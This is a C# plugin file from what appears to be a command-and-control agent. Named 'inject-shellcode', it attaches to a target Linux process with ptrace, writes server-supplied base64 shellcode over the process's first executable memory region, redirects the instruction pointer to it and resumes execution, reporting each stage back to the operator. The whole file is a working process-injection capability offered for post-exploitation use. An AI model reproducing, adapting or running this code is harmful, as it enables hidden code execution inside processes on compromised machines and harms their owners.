using System.Runtime.InteropServices;
using System.Text.Json.Serialization;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;

namespace Agent
{
    internal sealed class LinuxInjectEvent
    {
        [JsonPropertyName("stage")]
        public string Stage { get; set; } = string.Empty;

        [JsonPropertyName("pid")]
        public long Pid { get; set; }

        [JsonPropertyName("address")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Address { get; set; }

        [JsonPropertyName("injected")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public bool? Injected { get; set; }

        [JsonPropertyName("message")]
        public string Message { get; set; } = string.Empty;
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(LinuxInjectEvent))]
    internal partial class LinuxInjectJsonContext : JsonSerializerContext
    {
    }

    public class Plugin : IPlugin
    {
        public string Name => "inject-shellcode";
        private IMessageManager messageManager { get; set; }
        private ITokenManager tokenManager { get; set; }
        private ISpawner spawner { get; set; }

        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
            this.tokenManager = tokenManager;
            this.spawner = spawner;
        }

        public async Task Execute(ServerJob job)
        {
            InjectArgs? args;
            try
            {
                args = WireJson.Deserialize<InjectArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to parse arguments: {e.Message}", "invalid_arguments");
                return;
            }

            string message = string.Empty;
            if (args is null || !args.Validate(out message))
            {
                messageManager.WriteError(job.task.id, string.IsNullOrEmpty(message) ? "Invalid arguments." : message, "invalid_arguments");
                return;
            }

            byte[] buf;
            try
            {
                buf = Misc.Base64DecodeToByteArray(args.asm);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to decode payload bytes: {e.Message}", "invalid_base64");
                return;
            }

            if (buf.Length == 0)
            {
                messageManager.WriteError(job.task.id, "Empty payload bytes.", "invalid_arguments");
                return;
            }

            int paddedSize = (buf.Length + 7) & ~7;
            byte[] paddedBuf = new byte[paddedSize];
            Buffer.BlockCopy(buf, 0, paddedBuf, 0, buf.Length);

            int pidMax = GetProcPidMax();
            long victimPid = (long)args.pid;
            if (victimPid <= 0 || victimPid > pidMax)
            {
                messageManager.WriteError(job.task.id, "Argument not a valid PID. Aborting.", "invalid_pid");
                return;
            }

            // Attach to the victim process.
            if (PTrace.PtraceAttach(victimPid) < 0)
            {
                messageManager.WriteError(job.task.id, $"Failed to PTRACE_ATTACH: {Marshal.GetLastWin32Error()}", "ptrace_attach_failed");
                return;
            }

            bool continued = false;
            try
            {
                PTrace.Wait(null);

                messageManager.WriteNdJson(
                    job.task.id,
                    new LinuxInjectEvent
                    {
                        Stage = "attached",
                        Pid = victimPid,
                        Message = $"Attached to process with PID {victimPid}.",
                    },
                    LinuxInjectJsonContext.Default.LinuxInjectEvent);

                // Save old register state.
                PTrace.UserRegs oldRegs;
                if (PTrace.PtraceGetRegs(victimPid, out oldRegs) < 0)
                {
                    EmitNdJsonError(job.task.id, $"Failed to PTRACE_GETREGS: {Marshal.GetLastWin32Error()}", "ptrace_getregs_failed");
                    return;
                }

                long address = ParseMapsFile(victimPid);
                if (address < 0)
                {
                    EmitNdJsonError(job.task.id, $"Failed to locate executable section in /proc/{victimPid}/maps.", "maps_parse_failed");
                    return;
                }

                string hexAddress = $"0x{address:X}";

                messageManager.WriteNdJson(
                    job.task.id,
                    new LinuxInjectEvent
                    {
                        Stage = "injecting",
                        Pid = victimPid,
                        Address = hexAddress,
                        Message = $"Injecting payload at address {hexAddress}.",
                    },
                    LinuxInjectJsonContext.Default.LinuxInjectEvent);

                for (int i = 0; i < paddedBuf.Length; i += 8)
                {
                    ulong value = BitConverter.ToUInt64(paddedBuf, i);
                    if (PTrace.PtracePokeText(victimPid, address + i, value) < 0)
                    {
                        EmitNdJsonError(job.task.id, $"Failed to PTRACE_POKETEXT: {Marshal.GetLastWin32Error()}", "ptrace_poketext_failed");
                        return;
                    }
                }

                messageManager.WriteNdJson(
                    job.task.id,
                    new LinuxInjectEvent
                    {
                        Stage = "jumping",
                        Pid = victimPid,
                        Address = hexAddress,
                        Message = "Jumping to the injected code.",
                    },
                    LinuxInjectJsonContext.Default.LinuxInjectEvent);

                PTrace.UserRegs regs = oldRegs;
                regs.rip = (ulong)address;

                if (PTrace.PtraceSetRegs(victimPid, regs) < 0)
                {
                    EmitNdJsonError(job.task.id, $"Failed to PTRACE_SETREGS: {Marshal.GetLastWin32Error()}", "ptrace_setregs_failed");
                    return;
                }

                if (PTrace.PtraceCont(victimPid, IntPtr.Zero) < 0)
                {
                    EmitNdJsonError(job.task.id, $"Failed to PTRACE_CONT: {Marshal.GetLastWin32Error()}", "ptrace_cont_failed");
                    return;
                }

                continued = true;

                messageManager.WriteNdJson(
                    job.task.id,
                    new LinuxInjectEvent
                    {
                        Stage = "completed",
                        Pid = victimPid,
                        Address = hexAddress,
                        Injected = true,
                        Message = "Successfully injected and jumped to the code.",
                    },
                    LinuxInjectJsonContext.Default.LinuxInjectEvent,
                    completed: true);
            }
            catch (Exception e)
            {
                EmitNdJsonError(job.task.id, e.ToString(), "inject_error");
            }
            finally
            {
                if (!continued)
                {
                    try
                    {
                        PTrace.ptrace(PTRACE_DETACH, victimPid, IntPtr.Zero, IntPtr.Zero);
                    }
                    catch
                    {
                    }
                }
            }
        }

        private void EmitNdJsonError(string taskId, string error, string code)
        {
            messageManager.WriteNdJson(
                taskId,
                new ErrorOutput { Error = error, Code = code },
                StructuredOutputJsonContext.Default.ErrorOutput,
                completed: true,
                status: "error");
        }

        private const int PTRACE_DETACH = 17;
        const int PID_MAX = 32768;
        const int PID_MAX_STR_LENGTH = 64;

        private int GetProcPidMax()
        {
            string pidMaxFilePath = "/proc/sys/kernel/pid_max";

            try
            {
                using (StreamReader pidMaxFile = new StreamReader(pidMaxFilePath))
                {
                    return int.Parse(pidMaxFile.ReadToEnd());
                }
            }
            catch
            {
                return PID_MAX;
            }
        }

        private string GetPermissionsFromLine(string line)
        {
            int firstSpace = -1;
            int secondSpace = -1;

            for (int i = 0; i < line.Length; i++)
            {
                if (line[i] == ' ' && firstSpace == -1)
                {
                    firstSpace = i + 1;
                }
                else if (line[i] == ' ' && firstSpace != -1)
                {
                    secondSpace = i;
                    break;
                }
            }

            if (firstSpace != -1 && secondSpace != -1 && secondSpace > firstSpace)
            {
                return line.Substring(firstSpace, secondSpace - firstSpace);
            }

            return null;
        }

        private long GetAddressFromLine(string line)
        {
            int addressLastOccurrenceIndex = -1;

            for (int i = 0; i < line.Length; i++)
            {
                if (line[i] == '-')
                {
                    addressLastOccurrenceIndex = i;
                }
            }

            if (addressLastOccurrenceIndex == -1)
            {
                return -1;
            }

            string addressLine = line.Substring(0, addressLastOccurrenceIndex);
            return Convert.ToInt64(addressLine, 16);
        }

        private long ParseMapsFile(long victimPid)
        {
            string mapsFileName = $"/proc/{victimPid}/maps";

            try
            {
                using (StreamReader mapsFile = new StreamReader(mapsFileName))
                {
                    string line;
                    while ((line = mapsFile.ReadLine()) != null)
                    {
                        string permissions = GetPermissionsFromLine(line);

                        if (permissions == null)
                        {
                            continue;
                        }
                        else if (permissions.StartsWith("r-xp"))
                        {
                            return GetAddressFromLine(line);
                        }
                    }
                }
            }
            catch
            {
            }

            return -1;
        }
    }
}
